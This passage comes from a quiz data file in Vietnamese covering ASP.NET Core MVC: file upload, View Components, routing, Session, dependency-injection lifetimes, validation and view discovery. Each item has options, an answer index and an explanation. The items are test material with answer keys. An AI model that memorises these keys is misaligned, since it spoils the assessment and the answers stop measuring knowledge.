      '✅ Giải thích đáp án đúng: Bộ ba bắt buộc của Upload File trong ASP.NET Core MVC: `method="post"` + **`enctype="multipart/form-data"`** + kiểu **`IFormFile`** khớp tên `name`/`asp-for` (sau đó kiểm tra `if (avatarFile != null && avatarFile.Length > 0)`, kiểm tra đuôi file an toàn và lưu bằng `await avatarFile.CopyToAsync(fileStream)`).',
      '⚠️ Bảo mật khi lưu file upload: Không bao giờ dùng trực tiếp `avatarFile.FileName` gốc của người dùng để ghép đường dẫn mà nên lấy phần mở rộng hợp lệ (`.jpg`/`.png`) ghép với `Guid.NewGuid()` để chống tấn công Path Traversal (`../../`) và ghi đè file!'
    ].join('\n')
  },
  {
    difficulty: 'hard',
    difficultyRating: 1570,
    questionText: 'Trong ASP.NET Core MVC, khi bạn cần xây dựng một khối giao diện tái sử dụng (ví dụ: Giỏ hàng mini trên thanh Header hoặc Danh sách danh mục sản phẩm động ở Sidebar hiển thị trên mọi trang) mà khối này CẦN TỰ CHẠY LOGIC NGHIỆP VỤ / TRUY VẤN `DbContext` ĐỘC LẬP qua Dependency Injection thay vì phụ thuộc vào dữ liệu của từng Controller cha, thành phần nào được thiết kế chuẩn xác nhất cho bài toán này?',
    options: [
      'Sử dụng **View Component** (lớp kế thừa `ViewComponent` có hàm `InvokeAsync(...)` tiêm được DI/DbContext riêng và trả về `IViewComponentResult`).',
      'Bắt buộc phải viết trực tiếp câu lệnh mở `new SqlConnection` và truy vấn SQL ở ngay bên trong tệp `_Layout.cshtml`.',
      'Bắt buộc phải lặp lại đoạn mã truy vấn giỏ hàng và gán vào `ViewBag.Cart` ở tất cả 100 Action Methods trong mọi Controller của toàn bộ dự án.',
      'Sử dụng tệp `_ViewImports.cshtml` vì `_ViewImports.cshtml` được dùng để viết các truy vấn cơ sở dữ liệu bất đồng bộ.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi (Phân biệt **Partial View** vs **View Component** trong ASP.NET Core MVC):',
      '- **Partial View (`_StudentRow.cshtml`)**: rất nhẹ, chỉ dùng để **tách và tái sử dụng mã giao diện Razor** nhận dữ liệu truyền sẵn từ View/Controller cha (`<partial name="_Card" model="item" />`) — Partial View **không có lớp C# xử lý nghiệp vụ hay DI riêng**.',
      '- **View Component (`CartSummaryViewComponent : ViewComponent`)**: hoạt động như một "mini-Controller + mini-View" độc lập hoàn toàn với vòng đời định tuyến HTTP (không thể gọi trực tiếp qua URL trình duyệt!): nhận `AppDbContext` / `ICartService` qua Constructor DI, chạy `public async Task<IViewComponentResult> InvokeAsync()` và nhúng gọn vào `_Layout.cshtml` bằng `@await Component.InvokeAsync("CartSummary")`!',
      '✅ Giải thích đáp án đúng: Khối UI dùng chung có kèm truy vấn dữ liệu độc lập (Menu động, Giỏ hàng, Top thông báo) là bài toán sinh ra dành riêng cho **View Component**!',
      '⚠️ Lưu ý lịch sử nâng cấp: Trong ASP.NET MVC 5 cũ người ta hay dùng `@Html.Action("Cart", "Home")` kèm `[ChildActionOnly]`; lên ASP.NET Core MVC, `[ChildActionOnly]` đã bị loại bỏ và thay thế hoàn toàn bởi **View Component** nhanh và sạch hơn nhiều.'
    ].join('\n')
  },
  {
    difficulty: 'hard',
    difficultyRating: 1560,
    questionText: 'Trong ASP.NET Core MVC, so sánh kỹ thuật giữa hai kiểu khai báo giá trị trả về của một Action trả dữ liệu hoặc trang: `IActionResult` so với kiểu Generic `ActionResult<StudentDto>` (ra đời từ ASP.NET Core 2.1+), điểm mạnh vượt trội của `ActionResult<StudentDto>` là gì?',
    options: [
      '`ActionResult<StudentDto>` vừa trả được `NotFound()` / `BadRequest()`, vừa cho `return studentDto;` trực tiếp và cung cấp rõ kiểu dữ liệu đầu ra cho OpenAPI / Swagger.',
      '`ActionResult<StudentDto>` chỉ cho phép trả về đối tượng `StudentDto` thành công (HTTP 200), hoàn toàn bị lỗi biên dịch nếu bên trong hàm có nhánh `return NotFound();` hoặc `return BadRequest();`.',
      '`IActionResult` bắt buộc mọi nhánh `return` phải trả về cùng một tệp giao diện `.cshtml`, không thể vừa có nhánh trả `View()` vừa có nhánh trả `RedirectToAction()`.',
      '`ActionResult<T>` chỉ dùng được cho các kiểu nguyên thủy `int` và `bool`, không dùng được cho các lớp DTO hay ViewModel tự định nghĩa.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi (3 kiểu trả về của Action trong ASP.NET Core MVC / Web API):',
      '1. **Kiểu cụ thể (`StudentDto` hoặc `ViewResult`)**: rõ kiểu nhưng cứng nhắc — nếu không tìm thấy sinh viên thì không thể `return NotFound();`!',
      '2. **`IActionResult`**: cực kỳ linh hoạt cho MVC truyền thống (`if (sv == null) return NotFound(); if (!ModelState.IsValid) return View(vm); return RedirectToAction("Index");`), nhưng khi làm API trả dữ liệu thì Swagger không tự biết kiểu JSON trả về ở mã 200 nếu không gắn thêm `[ProducesResponseType(typeof(StudentDto), 200)]`.',
      '3. **`ActionResult<T>`**: kết hợp ưu điểm của cả hai! Lớp `ActionResult<T>` định nghĩa sẵn `implicit operator` từ cả `ActionResult` (`NotFound()`, `BadRequest()`, `Forbid()`) LẪN từ chính kiểu dữ liệu `T` (`return dto;` → tự bọc HTTP 200 JSON) và giúp Swagger/OpenAPI đọc được schema `T` tự động!',
      '✅ Giải thích đáp án đúng: Với MVC trả HTML View/Redirect ta thường dùng `IActionResult` (hoặc `Task<IActionResult>`), còn với các endpoint API trả dữ liệu JSON trong dự án, **`ActionResult<TDto>`** là chuẩn mực số 1!',
      '⚠️ Lưu ý nhỏ: C# không áp dụng implicit conversion trực tiếp trên giao diện (`interface`), nên nếu kết quả của bạn đang ở biến kiểu giao diện `IEnumerable<StudentDto> list` muốn trả về từ `ActionResult<IEnumerable<StudentDto>>`, hãy bọc `return Ok(list);` hoặc dùng `List<StudentDto>`!'
    ].join('\n')
  },
  {
    difficulty: 'hard',
    difficultyRating: 1550,
    questionText: [
      'Khi xây dựng một ứng dụng ASP.NET MVC quy mô lớn cần tách biệt rõ phân hệ Quản trị viên (`/Admin/Products/Index`, `/Admin/Users/Index`) với phân hệ Khách hàng công khai (`/Products/Index`) để hai phân hệ có thể có các Controller trùng tên (`ProductsController`) mà không xung đột, tính năng tổ chức thư mục và định tuyến chuẩn nào của ASP.NET MVC được sử dụng?'
    ].join('\n'),
    options: [
      'Dùng **Areas**: tạo thư mục `Areas/Admin/...`, gắn **`[Area("Admin")]`** lên Controller quản trị và đăng ký route `"{area:exists}/{controller=Home}/{action=Index}/{id?}"` trước `default`.',
      'Tạo hai tệp `ProductsController.cs` nằm chung trong cùng một thư mục `Controllers` gốc và cùng một `namespace` để trình biên dịch tự chọn ngẫu nhiên.',
      'Đặt tất cả các trang quản trị vào bên trong thư mục tệp tĩnh `wwwroot/css` để trình duyệt tự biên dịch mã C#.',
      'Đổi tên lớp `AppDbContext` thành `AdminController` để gộp tầng cơ sở dữ liệu và tầng giao diện vào làm một.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi (**Areas trong ASP.NET MVC / Core MVC**):',
      '- **Areas** chia một ứng dụng Web MVC lớn thành các phân hệ chức năng bán độc lập (ví dụ `Areas/Admin`, `Areas/Teacher`, `Areas/Identity`), mỗi Area có bộ thư mục `Controllers`, `Models`, `Views` riêng của nó!',
      '- Trên ASP.NET Core MVC: gắn attribute **`[Area("Admin")]`** (kèm `[Authorize(Roles = "Admin")]`) lên các Controller trong vùng Admin, dùng Tag Helper `asp-area="Admin"` trên các thẻ `<a>` / `<form>`, và khai báo route `"{area:exists}/{controller=Dashboard}/{action=Index}/{id?}"` **ở phía TRÊN** route `default`!',
      '✅ Giải thích đáp án đúng: Tổ hợp `Areas/<AreaName>/...` + `[Area("Admin")]` + `{area:exists}` là kiến trúc phân vùng chuẩn mực của mọi đồ án Web bán hàng / Quản lý đào tạo bằng ASP.NET MVC.',
      '⚠️ Bẫy cực hay gặp khi dùng Tag Helper trong Area: Khi bạn đang đứng ở một trang bên trong Area `Admin`, mọi link `<a asp-controller="Home" asp-action="Index">` mặc định sẽ giữ nguyên `area="Admin"` (`/Admin/Home/Index`); muốn bấm nút "Về trang chủ khách hàng" thoát khỏi Area, bạn phải ghi rõ **`asp-area=""`**!'
    ].join('\n')
  },
  {
    difficulty: 'hard',
    difficultyRating: 1540,
    questionText: [
      'Cho đoạn mã định tuyến bằng thuộc tính (**Attribute Routing**) kết hợp ràng buộc kiểu tham số (**Route Constraints**) trên một Controller trong ASP.NET Core MVC:',
      '```csharp',
      '[Route("khoa-hoc")]',
      'public class CourseController : Controller {',
      '    [HttpGet("{id:int:min(1)}")]',
      '    public IActionResult Details(int id) => View();',
      '',
      '    [HttpGet("{slug:minlength(3)}")]',
      '    public IActionResult DetailsBySlug(string slug) => View();',
      '}',
      '```',
      'Khi người dùng lần lượt gửi hai yêu cầu `GET /khoa-hoc/15` và `GET /khoa-hoc/lap-trinh-dotnet`, hệ thống định tuyến sẽ phân phối tới Action nào?'
    ].join('\n'),
    options: [
      '`GET /khoa-hoc/15` khớp `{id:int:min(1)}` gọi `Details(15)`, còn `GET /khoa-hoc/lap-trinh-dotnet` trượt sang khớp `{slug:minlength(3)}` gọi `DetailsBySlug("lap-trinh-dotnet")`.',
      'Cả hai yêu cầu đều gây lỗi `AmbiguousMatchException` vì ASP.NET Core MVC cấm hai Action `[HttpGet]` trong cùng một Controller nhận cùng số lượng phân đoạn URL.',
      '`GET /khoa-hoc/15` bị lỗi 404 vì tiền tố `[Route("khoa-hoc")]` trên lớp không được ghép nối với đường dẫn tương đối `"{id:int:min(1)}"` trên phương thức.',
      '`GET /khoa-hoc/0` vẫn gọi được vào phương thức `Details(0)` vì ràng buộc `:min(1)` chỉ là ghi chú văn bản không được kiểm tra.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi (**Attribute Routing & Route Constraints** trong ASP.NET MVC):',
      '1. **Ghép nối tiền tố cấp lớp + cấp Action**: `[Route("khoa-hoc")]` trên Controller đóng vai trò tiền tố gốc, nối với `[HttpGet("{id:int:min(1)}")]` (không bắt đầu bằng dấu `/`) thành mẫu đầy đủ `khoa-hoc/{id:int:min(1)}`. (Lưu ý: nếu ở Action viết dấu `/` hoặc `~/` ở đầu như `[HttpGet("/trang-chu")]`, nó sẽ ghi đè bỏ qua tiền tố của lớp!).',
      '2. **Sức mạnh của Route Constraints (`:int`, `:guid`, `:min(1)`, `:range(1,100)`, `:alpha`, `:minlength(3)`)**: không chỉ chặn sớm dữ liệu rác (ví dụ `/khoa-hoc/0` hay `/khoa-hoc/-5` không thỏa `:min(1)` và không đủ 3 ký tự cho `minlength(3)` nên trả ngay **404 Not Found**), mà còn giúp **phân biệt hai Action có cùng cấu trúc URL** (1 Action nhận ID số, 1 Action nhận chuỗi Slug chuẩn SEO)!',
      '✅ Giải thích đáp án đúng: `/khoa-hoc/15` vào `Details(15)` và `/khoa-hoc/lap-trinh-dotnet` vào `DetailsBySlug("lap-trinh-dotnet")` trơn tru 100%.',
      '⚠️ Bẫy thực hành: Nếu bạn xóa ràng buộc `:int` đi mà để hai Action cùng là `[HttpGet("{id}")]` và `[HttpGet("{slug}")]`, lúc đó bộ định tuyến không phân biệt được nên mới ném **`AmbiguousMatchException`**!'
    ].join('\n')
  },
  {
    difficulty: 'hard',
    difficultyRating: 1530,
    questionText: 'Khi cần đọc và ghi trạng thái phiên đăng nhập hoặc giỏ hàng tạm trong `HttpContext.Session` của một ứng dụng **ASP.NET Core MVC** (khác với ASP.NET MVC 5 cũ vốn bật sẵn `Session["key"]` lưu mọi `object` trực tiếp), hai bước cấu hình nào là BẮT BUỘC trong `Program.cs` và dữ liệu lưu vào `Session` trong ASP.NET Core tuân theo quy tắc gì?',
    options: [
      'Đăng ký `AddDistributedMemoryCache()` + `AddSession()` và bật **`app.UseSession()`** trước `MapControllerRoute`; đồng thời đối tượng phức tạp phải tuần tự hóa sang chuỗi JSON.',
      'Trong ASP.NET Core MVC không cần đăng ký bất kỳ dịch vụ hay middleware nào, cứ gán trực tiếp `Session["Cart"] = new SqlConnection();` là chạy được ngay.',
      'Middleware `app.UseSession()` bắt buộc phải đặt ở dòng cuối cùng phía SAU `app.Run()` trong tệp `Program.cs`.',
      '`HttpContext.Session` lưu trữ toàn bộ dữ liệu trực tiếp bên trong localStorage của trình duyệt phía khách hàng nên người dùng có thể mở F12 sửa số tiền tùy ý.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi (Khác biệt rất hay hỏi giữa **Session của ASP.NET Core MVC** và **MVC 5 cổ điển**):',
      '- Trong MVC 5 cũ (`.NET Framework`, chế độ mặc định `InProc`), `Session["User"] = obj;` bật sẵn và lưu thẳng tham chiếu C# trên RAM của 1 máy chủ đơn lẻ (khó mở rộng ra cụm nhiều server / Load Balancer!).',
      '- Trong **ASP.NET Core MVC**, để nhẹ và sẵn sàng mở rộng đa máy chủ (Cloud/Redis), Session là thành phần tùy chọn cần bật qua 2 bước trong `Program.cs`:',
      '  1. Đăng ký backing store + dịch vụ: `builder.Services.AddDistributedMemoryCache();` (hoặc Redis) + **`builder.Services.AddSession(opt => opt.IdleTimeout = TimeSpan.FromMinutes(30));`**.',
      '  2. Đưa vào pipeline: **`app.UseSession();`** (sau `UseRouting()`, trước `MapControllerRoute()`).',
      '- Và vì hỗ trợ Distributed Cache (như Redis), `HttpContext.Session` chỉ nhận dữ liệu tuần tự hóa được (`SetString`, `GetString`, `SetInt32`, `GetInt32`, hoặc viết Extension Method `SetObjectAsJson` / `GetObjectFromJson`).',
      '✅ Giải thích đáp án đúng: Trình duyệt chỉ giữ một Cookie mã phiên `SessionId` (không giữ dữ liệu thật!), còn dữ liệu thật nằm an toàn ở bộ nhớ Server/Distributed Cache.',
      '⚠️ Bẫy rất hay gặp khi quên `app.UseSession()`: Nếu chỉ `AddSession()` mà quên `app.UseSession()`, ngay khi Controller chạm vào `HttpContext.Session` sẽ nổ lỗi `InvalidOperationException: Session has not been configured for this application or request`!'
    ].join('\n')
  },

  // ==================== MEDIUM (24 câu) ====================
  {
    difficulty: 'medium',
    difficultyRating: 1440,
    questionText: 'Trong mẫu kiến trúc **M – V – C (Model – View – Controller)** áp dụng cho ASP.NET MVC, nguyên lý Phân tách mối quan tâm (**Separation of Concerns — SoC**) phân định trách nhiệm của 3 thành phần `Model`, `View` và `Controller` như thế nào?',
    options: [
      '**Model** phụ trách cấu trúc dữ liệu, xác thực và nghiệp vụ; **View** trình bày giao diện HTML/Razor; còn **Controller** tiếp nhận HTTP Request, điều phối Model và chọn kết quả trả về.',
      '**View** chịu trách nhiệm mở kết nối SQL Server và chạy các giao dịch chuyển tiền; **Controller** chỉ dùng để viết mã định kiểu màu sắc CSS; còn **Model** chỉ là các tập tin hình ảnh `.png`.',
      '**Controller** lưu trữ trực tiếp toàn bộ các bảng dữ liệu vật lý thay cho SQL Server; **Model** xử lý định tuyến URL; còn **View** kiểm tra chữ ký bảo mật JWT.',
      'Ba thành phần Model, View và Controller thực chất đều viết gộp chung toàn bộ mã SQL, nghiệp vụ và HTML vào bên trong một tập tin `.aspx.cs` duy nhất.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi (Trái tim của kiến trúc MVC):',
      '- **Model**: dữ liệu & logic miền nghiệp vụ (Entities, ViewModels, Data Annotations, Business Services) — hoàn toàn không phụ thuộc vào HTML hay HTTP.',
      '- **View (`.cshtml`)**: tầng hiển thị thụ động ("dumb view") biến Model thành HTML sạch cho trình duyệt — không chứa logic truy vấn CSDL hay xử lý nghiệp vụ phức tạp.',
      '- **Controller (`*Controller.cs`)**: nhạc trưởng điều phối luồng HTTP Request → gọi Service/Model → trả `IActionResult` (`View`, `RedirectToAction`, `Json`...).',
      '✅ Giải thích đáp án đúng: Phân tách rõ ràng giúp giao diện dễ nâng cấp, logic dễ tái sử dụng và đặc biệt cho phép viết **Unit Test** độc lập cho `Controller` và `Model` mà không cần chạy máy chủ Web hay trình duyệt!',
      '⚠️ Quy tắc kiểm tra nhanh trong bài thi: Hễ phương án nào cho **View gọi thẳng xuống Database** hoặc cho **Model phụ thuộc vào `HttpContext`/HTML** là vi phạm nguyên lý MVC!'
    ].join('\n')
  },
  {
    difficulty: 'medium',
    difficultyRating: 1430,
    questionText: 'Khi so sánh kiến trúc **ASP.NET MVC** với công nghệ cũ **ASP.NET Web Forms** (trên nền tảng .NET, nơi các trang `.aspx` kế thừa từ lớp `System.Web.UI.Page` — câu hỏi trong PDF ôn tập .NET), điểm khác biệt kiến trúc căn bản nhất là gì?',
    options: [
      'Web Forms dựa trên `PostBack` và **`ViewState`** nặng nề; còn ASP.NET MVC tuân thủ **HTTP Stateless**, loại bỏ hoàn toàn `ViewState`, kiểm soát sạch HTML và hỗ trợ Unit Test vượt trội.',
      'ASP.NET MVC bắt buộc mọi trang đều phải nhúng trường ẩn `__VIEWSTATE` nặng hàng megabyte để giữ trạng thái nút bấm, còn ASP.NET Web Forms hoàn toàn không có `ViewState`.',
      'Trong ASP.NET Web Forms, một trang Web Form kế thừa từ lớp `System.Windows.Forms.Form`, còn trong ASP.NET MVC thì Controller kế thừa từ lớp `System.Web.UI.Page`.',
      'ASP.NET MVC chỉ tạo được các trang văn bản đen trắng không hỗ trợ JavaScript, AJAX hay CSS Bootstrap như Web Forms.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi (Vừa nắm vững bản chất MVC hiện đại, vừa trả lời đúng các câu hỏi Web nền tảng trong PDF ôn tập!):',
      '- Trong **ASP.NET Web Forms** cổ điển: mỗi trang `.aspx` kế thừa **`System.Web.UI.Page`**, các server controls kế thừa `System.Web.UI.Control`, kiểm tra tải lại trang qua `Page.IsPostBack` và duy trì trạng thái qua thẻ ẩn **`__VIEWSTATE`**.',
      '- Trong **ASP.NET MVC / Core MVC**: loại bỏ hoàn toàn `ViewState` và mô hình PostBack giả lập; định tuyến URL thân thiện chuẩn SEO (`/san-pham/laptop`) tới thẳng **Controller Action**, trả về HTML gọn nhẹ tích hợp cực mượt với Bootstrap, Tailwind, Fetch/AJAX và dễ dàng Unit Test!',
      '✅ Giải thích đáp án đúng: Không có `ViewState`, tôn trọng HTTP Stateless, SoC rõ ràng, kiểm soát trọn vẹn HTML và dễ Unit Test chính là 4 lý do khiến ASP.NET MVC thay thế Web Forms.',
      '⚠️ Đính chính lỗi tài liệu cũ: Trong file PDF tiếng Anh trên mạng (trang 46), có câu in sai đáp án Web Form kế thừa `System.Web.UI.Form` — lớp đúng trong .NET là **`System.Web.UI.Page`**!'
    ].join('\n')
  },
  {
    difficulty: 'medium',
    difficultyRating: 1420,
    questionText: 'So sánh hai cách truyền dữ liệu từ Controller sang View trong cùng một HTTP Request là **`ViewData`** và **`ViewBag`** trong ASP.NET MVC, phát biểu nào sau đây là CHÍNH XÁC tuyệt đối?',
    options: [
      '`ViewData` là từ điển khóa chuỗi lưu kiểu `object` cần ép kiểu khi tính toán/lặp; còn `ViewBag` là lớp bọc kiểu **`dynamic`** dùng chung vùng nhớ với `ViewData` không cần ép kiểu.',
      '`ViewBag` lưu dữ liệu trên cơ sở dữ liệu SQL Server nên tồn tại vĩnh viễn qua nhiều lần chuyển hướng `RedirectToAction`, còn `ViewData` chỉ tồn tại trong 1 request.',
      '`ViewBag` kiểm tra lỗi gõ sai tên thuộc tính ngay tại thời điểm biên dịch (compile-time type safety) kèm gợi ý IntelliSense đầy đủ như `@model`.',
      '`ViewData` và `ViewBag` lưu ở hai vùng nhớ tách biệt hoàn toàn: gán `ViewData["Count"] = 5;` thì đọc `ViewBag.Count` trên View sẽ luôn ra `null`.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi (`ViewData` vs `ViewBag` vs `@model` Strongly-Typed View):',
      '- **Cùng chung 1 kho lưu trữ bên dưới!** `ViewBag` thực chất chỉ là một wrapper dùng kiểu **`dynamic`** (DLR C# 4.0) trỏ thẳng vào từ điển `ViewData`: nếu trong Controller bạn gán `ViewData["Note"] = "Xin chào";` thì sang View bạn viết `@ViewBag.Note` vẫn in ra `"Xin chào"` bình thường!',
      '- Khác biệt cú pháp: Với `ViewData["Students"]`, khi muốn duyệt `foreach` trên View bạn **bắt buộc phải ép kiểu** `(IEnumerable<Student>)ViewData["Students"]` và kiểm tra `null`; còn `ViewBag.Students` là `dynamic` nên phân giải lúc runtime không cần ép kiểu.',
      '✅ Giải thích đáp án đúng: Với dữ liệu chính của màn hình, luôn ưu tiên **Strongly-Typed View (`@model`)**, chỉ dùng `ViewData["Title"]` / `ViewBag` cho dữ liệu phụ nhỏ lẻ.',
      '⚠️ Lưu ý bẫy thi: Cả `ViewData` lẫn `ViewBag` đều không bắt lỗi gõ sai tên lúc compile và **đều biến mất về `null` nếu gọi `RedirectToAction`**!'
    ].join('\n')
  },
  {
    difficulty: 'medium',
    difficultyRating: 1410,
    questionText: 'Trong một tệp giao diện Razor Strongly-Typed View (`.cshtml`), sự khác biệt cú pháp giữa từ khóa viết thường **`@model`** (ở dòng đầu trang) và từ khóa viết hoa chữ M **`@Model`** (ở phần thân HTML bên dưới) là gì?',
    options: [
      '**`@model`** (chữ `m` thường) là chỉ thị khai báo **kiểu dữ liệu** ở đầu trang, còn **`@Model`** (chữ `M` hoa) là thuộc tính truy cập **đối tượng dữ liệu thực tế** truyền sang từ Controller.',
      '`@Model` (chữ `M` hoa) dùng để khai báo kiểu dữ liệu ở dòng đầu tiên của tệp `.cshtml`, còn `@model` (chữ `m` thường) dùng để in từng thuộc tính ra thẻ HTML.',
      'Hai cách viết `@model` và `@Model` không phân biệt chữ hoa chữ thường trong Razor nên có thể đổi chỗ tự do cho nhau ở mọi vị trí.',
      'Một tệp `.cshtml` đơn lẻ được phép khai báo liên tiếp 3 dòng `@model Student`, `@model Teacher`, `@model Course` ở đầu trang để nhận 3 tham số riêng.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Quy tắc cú pháp cực hay bị gõ nhầm khi làm bài thi viết code / trắc nghiệm Razor:',
      '- **`@model <TypeName>` (`m` thường — Directive)**: đặt ở đầu tệp `.cshtml`, báo cho trình biên dịch Razor kế thừa trang từ `RazorPage<StudentViewModel>` để bật kiểm tra kiểu tĩnh và IntelliSense!',
      '- **`@Model` (`M` hoa — Property)**: chính là thuộc tính `public TModel Model { get; }` chứa thể hiện dữ liệu mà Controller truyền sang qua `return View(studentObj);` — dùng trong thân HTML để đọc `@Model.Id`, `@Model.FullName`, `@foreach (var item in Model.Items)`!',
      '✅ Giải thích đáp án đúng: Nhớ câu thần chú 6 chữ: **`@model` khai báo KIỂU, `@Model` đọc DỮ LIỆU**!',
      '⚠️ Câu hỏi mở rộng rất thực tế: Vì mỗi View chỉ có tối đa **1 dòng `@model`**, làm sao khi một màn hình Trang chủ cần hiển thị cùng lúc cả Danh sách Khóa học mới, Danh sách Giảng viên VÀ Thống kê? Câu trả lời chuẩn: Tạo một lớp **`HomeDashboardViewModel`** gom cả 3 danh sách đó thành 3 thuộc tính bên trong rồi khai báo `@model HomeDashboardViewModel`!'
    ].join('\n')
  },
  {
    difficulty: 'medium',
    difficultyRating: 1400,
    questionText: 'So sánh 3 vòng đời đăng ký dịch vụ Dependency Injection (Service Lifetimes) chuẩn trong ASP.NET Core MVC là **`AddTransient`**, **`AddScoped`** và **`AddSingleton`**, phát biểu nào mô tả CHÍNH XÁC số lần khởi tạo đối tượng của từng loại?',
    options: [
      '**`Transient`** tạo mới ở mỗi lần yêu cầu inject; **`Scoped`** tạo đúng 1 thể hiện dùng chung cho mỗi HTTP Request; còn **`Singleton`** tạo 1 thể hiện duy nhất cho toàn bộ vòng đời ứng dụng.',
      '`Scoped` tạo mới đối tượng ở từng dòng lệnh gọi hàm, `Transient` chỉ tạo 1 đối tượng duy nhất cho toàn bộ máy chủ, còn `Singleton` tạo mới đối tượng theo từng HTTP Request.',
      'Cả ba phương thức `AddTransient`, `AddScoped` và `AddSingleton` đều hủy đối tượng ngay trước khi Action của Controller kịp trả kết quả HTML về cho người dùng.',
      'Dịch vụ đăng ký bằng `AddSingleton` không bao giờ cần quan tâm tới an toàn đa luồng (thread-safety) vì máy chủ Web chỉ phục vụ tối đa 1 người dùng mỗi ngày.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức nền tảng số 1 của **ASP.NET Core Dependency Injection** (học 1 lần dùng suốt sự nghiệp .NET!):',
      '- **`AddTransient<IService, Service>()`**: nhẹ, không giữ trạng thái (stateless validators, formatters, email message builders) → ai xin cũng `new` mới.',
      '- **`AddScoped<IRepo, Repo>()`** (và **`AddDbContext<AppDbContext>()`**): chuẩn mực nhất cho các dịch vụ gắn theo **1 phiên HTTP Request / Unit of Work** → nếu trong 1 request cả `OrderController` và `PaymentService` đều xin `AppDbContext` (hoặc `IOrderRepository`), DI Container đưa **cùng đúng 1 instance** cho cả hai, và tự `Dispose` khi request kết thúc!',
      '- **`AddSingleton<ICache, MemoryCacheService>()`**: cấu hình toàn cục, in-memory cache → tạo 1 lần dùng mãi cho mọi request đồng thời!',
      '✅ Giải thích đáp án đúng: Định nghĩa rõ nét ranh giới theo lần gọi (`Transient`), theo HTTP Request (`Scoped`) và theo vòng đời toàn ứng dụng (`Singleton`).',
      '⚠️ Bẫy thường gặp: Mọi dịch vụ đăng ký `Singleton` bắt buộc phải viết **Thread-Safe** (an toàn đa luồng) và không được giữ trực tiếp `DbContext` (`Scoped`)!'
    ].join('\n')
  },
  {
    difficulty: 'medium',
    difficultyRating: 1390,
    questionText: [
      'Trong một Action `[HttpPost]` xử lý biểu mẫu đăng ký tài khoản của ASP.NET MVC:',
      '```csharp',
      '[HttpPost]',
      'public IActionResult Register(RegisterViewModel model) {',
      '    if (!ModelState.IsValid) {',
      '        return View(model);',
      '    }',
      '    // Lưu vào CSDL...',
      '    return RedirectToAction("Login");',
      '}',
      '```',
      'Thuộc tính `ModelState.IsValid` kiểm tra điều gì, và tại sao khi không hợp lệ ta lại viết `return View(model);` (truyền lại `model`) thay vì `return RedirectToAction("Register");`?'
    ].join('\n'),
    options: [
      '`ModelState.IsValid` kiểm tra ép kiểu thành công và thỏa toàn bộ Data Annotations / `AddModelError`; việc `return View(model)` giữ lại dữ liệu vừa gõ kèm thông báo lỗi trên form.',
      '`ModelState.IsValid` tự động kết nối xuống SQL Server để kiểm tra xem bảng `Users` đã chạy `Add-Migration` hay chưa.',
      'Nếu thay `return View(model);` bằng `return RedirectToAction("Register");`, toàn bộ thông báo lỗi trong `ModelState` và dữ liệu người dùng vừa nhập vẫn tự động hiện nguyên vẹn trên biểu mẫu.',
      'Kiểm tra `ModelState.IsValid` trên Server là dư thừa không cần thiết nếu trên trình duyệt đã nhúng thư viện kiểm tra bằng JavaScript.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi về **Server-side Model Validation trong ASP.NET MVC**:',
      '1. Trước khi bước vào thân hàm `Register(...)`, Model Binder đã tự động gán dữ liệu và chạy toàn bộ bộ kiểm tra Data Annotations trên `RegisterViewModel`, ghi mọi lỗi vi phạm vào từ điển **`ModelState`**.',
      '2. Bạn cũng có thể thêm lỗi nghiệp vụ tùy chỉnh (ví dụ kiểm tra trùng Email dưới DB): **`ModelState.AddModelError("Email", "Email này đã được sử dụng!");`** → lập tức làm `ModelState.IsValid` chuyển sang `false`!',
      '3. Khi `return View(model);`, Razor giữ lại toàn bộ dữ liệu người dùng đã điền và hiển thị lỗi qua `<span asp-validation-for="Email"></span>` / `@Html.ValidationMessageFor(...)`.',
      '✅ Giải thích đáp án đúng: Nếu dùng `RedirectToAction`, trình duyệt tạo request `GET` mới làm xóa trắng cả form lẫn `ModelState`!',
      '⚠️ Cảnh báo bảo mật: Luôn bắt buộc kiểm tra **`if (!ModelState.IsValid)` ở phía Server** ngay cả khi đã bật Client-side Validation, vì kẻ xấu có thể tắt JavaScript hoặc gọi thẳng bằng Postman!'
    ].join('\n')
  },
  {
    difficulty: 'medium',
    difficultyRating: 1380,
    questionText: 'Theo quy ước tìm kiếm View mặc định (**View Discovery Convention**) của ASP.NET MVC, khi phương thức `public IActionResult Details()` nằm trong lớp `ProductsController` kết thúc bằng câu lệnh không tham số tên view `return View(product);`, Razor View Engine sẽ tìm tệp `.cshtml` ở những đường dẫn nào theo thứ tự?',
    options: [
      'Tìm trước tiên tại **`Views/Products/Details.cshtml`**, và nếu không thấy sẽ tìm tiếp tại **`Views/Shared/Details.cshtml`**.',
      'Chỉ tìm duy nhất tại thư mục gốc `wwwroot/Details.html` mà không quan tâm tới tên của lớp Controller hiện tại.',
      'Tìm tại `Controllers/ProductsController/Details.cs` nằm chung thư mục với mã nguồn của lớp Controller.',
      'Bắt buộc lập trình viên lúc nào cũng phải viết đường dẫn tuyệt đối ổ đĩa `return View("C:\\Project\\Details.cshtml");`.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi (**Convention over Configuration** — Quy ước thay cho cấu hình rườm rà trong ASP.NET MVC):',
      '- Tên lớp `ProductsController` (bỏ hậu tố `Controller` còn **`Products`**) ánh xạ tự động tới thư mục con **`Views/Products/`**.',
      '- Tên Action `Details` ánh xạ tự động tới tên tệp **`Details.cshtml`**.',
      '- Thứ tự tìm kiếm chuẩn của Razor View Engine: (1) `Views/{ControllerName}/{ActionName}.cshtml` → (2) `Views/Shared/{ActionName}.cshtml` (nếu đang ở trong Area thì tìm `Areas/{Area}/Views/{Controller}/{Action}.cshtml` → `Areas/{Area}/Views/Shared/{Action}.cshtml` → `Views/Shared/{Action}.cshtml`).',
